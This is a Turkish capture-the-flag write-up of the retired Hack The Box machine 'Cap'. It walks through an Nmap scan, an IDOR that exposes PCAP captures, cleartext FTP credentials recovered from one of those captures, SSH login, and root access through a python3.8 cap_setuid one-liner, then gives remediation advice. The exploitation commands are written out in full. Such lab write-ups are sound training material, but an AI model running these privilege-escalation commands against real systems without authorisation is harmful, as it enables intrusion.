

---

\<div class="writeup-header">   \<span class="section-index">HACK THE BOX / RETIRED MACHINE\</span>   \<h1>Cap\<span style="color: var(--accent)">.\</span>\</h1>   \<p>IDOR · Cleartext Credentials · Linux Capabilities\</p> \</div>

\<div class="machine-info">   \<div class="info-item">     \<span>PLATFORM\</span>     \<strong>Hack The Box\</strong>   \</div>   \<div class="info-item">     \<span>OS\</span>     \<strong>Linux\</strong>   \</div>   \<div class="info-item">     \<span>DIFFICULTY\</span>     \<strong class="accent-text">EASY\</strong>   \</div>   \<div class="info-item">     \<span>TARGET IP\</span>     \<strong>10.129.213.109\</strong>   \</div> \</div>

\<div class="writeup-content" markdown="1">

## 01 / Reconnaissance

İlk olarak hedef sistemdeki açık portları ve servisleri belirlemek için Nmap taraması gerçekleştirildi:

```bash
nmap -sC -sV -p- --min-rate 5000 -oN nmap.txt 10.129.213.109
```

Tarama sonucunda üç açık port tespit edildi:

| Port | Servis |
| ---- | ------ |
| 21   | FTP    |
| 22   | SSH    |
| 80   | HTTP   |

Açık portlar incelendiğinde FTP, SSH ve HTTP servislerinin çalıştığı görüldü. İlk olarak web uygulaması üzerinde keşif yapılmasına karar verildi.

## 02 / IDOR & PCAP Analysis

Web uygulaması incelendiğinde `/data/0` adresinin ağ trafiği kayıtlarına erişim sağladığı görüldü.

URL içerisindeki kayıt numarası değiştirilerek farklı PCAP dosyalarına erişilebildi. Bu durum IDOR (Insecure Direct Object Reference) zafiyetini ortaya çıkardı.

IDOR, uygulamanın kullanıcı tarafından talep edilen nesneye erişim yetkisini sunucu tarafında yeterince kontrol etmemesi sonucunda oluşur. Bu durumda kullanıcı, normalde erişmemesi gereken başka kayıtlara ulaşabilir.

İndirilen PCAP dosyası Wireshark ile analiz edildi. FTP trafiği incelendiğinde bağlantı sırasında kullanılan kimlik bilgileri tespit edildi:

```text
Username: nathan
Password: Buck3tH4TF0RM3!
```

FTP protokolünün şifreleme sağlamaması nedeniyle kullanıcı adı ve parola ağ trafiğinde açık şekilde görülebiliyordu.

Elde edilen bilgiler, sonraki aşamada sisteme erişmek için kullanılacaktı.

## 03 / Initial Access

PCAP analizinden elde edilen kimlik bilgileriyle SSH bağlantısı kuruldu:

```bash
ssh nathan@10.129.213.109
```

Başarılı bağlantının ardından `nathan` kullanıcısı olarak sisteme erişim sağlandı.

Mevcut kullanıcı ve sistem bilgilerini kontrol etmek için aşağıdaki komutlar kullanılabilir:

```bash
whoami
id
hostname
```

Kullanıcı flag'i aşağıdaki komutla okundu:

```bash
cat user.txt
```

Böylece ilk erişim aşaması tamamlandı.

## 04 / Privilege Escalation

İlk erişim sonrasında hedef sistemde root yetkisine ulaşmak için ayrıcalık yükseltme yöntemleri araştırıldı.

Linux sistemlerde dosyalara atanmış özel yetenekleri (Capabilities) kontrol etmek için `getcap` komutu kullanıldı:

```bash
getcap -r / 2>/dev/null
```

Komutun çıktısında dikkat çeken satır:

```text
/usr/bin/python3.8 = cap_setuid,cap_net_bind_service+eip
```

Burada özellikle `cap_setuid` yeteneği önemliydi.

Linux Capabilities, geleneksel root yetkilerini daha küçük ve belirli ayrıcalıklara böler. `cap_setuid` yeteneği ise bir işlemin kullanıcı kimliğini değiştirmesine izin verir.

Python yorumlayıcısına bu yeteneğin verilmiş olması, mevcut kullanıcının root yetkisine geçebilmesine imkân tanıyordu.

Python kullanılarak işlem kimliği root olarak değiştirildi ve yeni bir shell başlatıldı:

```bash
/usr/bin/python3.8 -c 'import os; os.setuid(0); os.system("/bin/bash")'
```

Root erişimi aşağıdaki komutla doğrulandı:

```bash
id
```

Son olarak root flag okundu:

```bash
cat /root/root.txt
```

Böylece makinede yetki yükseltme aşaması da tamamlandı.

## 05 / Attack Chain

| Aşama                  | Bulgu / Teknik                                      |
| :--------------------- | :-------------------------------------------------- |
| Reconnaissance         | Nmap port ve servis taraması                        |
| Enumeration            | HTTP uygulamasının incelenmesi                      |
| Vulnerability          | IDOR                                                |
| Information Disclosure | PCAP üzerinden FTP bilgilerinin elde edilmesi       |
| Initial Access         | SSH ile `nathan` kullanıcısına erişim               |
| Privilege Escalation   | Linux Capabilities yanlış yapılandırması            |
| Root Access            | Python `cap_setuid` yeteneğinin kötüye kullanılması |

## 06 / Remediation

**IDOR:** Kullanıcıların yalnızca yetkili oldukları kayıtlara erişebilmesi için sunucu tarafında nesne bazlı erişim kontrolü uygulanmalıdır. Kullanıcıdan gelen kayıt numaralarına doğrudan güvenilmemelidir.

**Credential Security:** FTP gibi şifrelenmemiş protokoller yerine SFTP veya SSH tercih edilmelidir. Kimlik bilgileri ağ trafiğinde açık metin olarak gönderilmemelidir.

**Linux Capabilities:** Dosyalara gereksiz yetenekler atanmamalıdır. Özellikle `cap_setuid` gibi ayrıcalıklı yeteneklere sahip dosyalar düzenli olarak denetlenmelidir.

## 07 / Key Takeaways

Bu makinede üç önemli konuda pratik kazanıldı:

- **IDOR:** URL içerisindeki nesne tanımlayıcısının değiştirilmesiyle yetkisiz verilere erişilebildiğini gözlemledim.
- **PCAP Analysis:** Wireshark kullanarak ağ trafiğini analiz ettim ve FTP üzerinden gönderilen kimlik bilgilerini tespit ettim.
- **Linux Capabilities:** `getcap` komutuyla ayrıcalıklı dosyaları belirledim ve `cap_setuid` yanlış yapılandırmasını kullanarak root erişimi elde ettim.

---

\<a href="{{ '/' | relative_url }}">← Ana Sayfaya Dön\</a>

\</div>
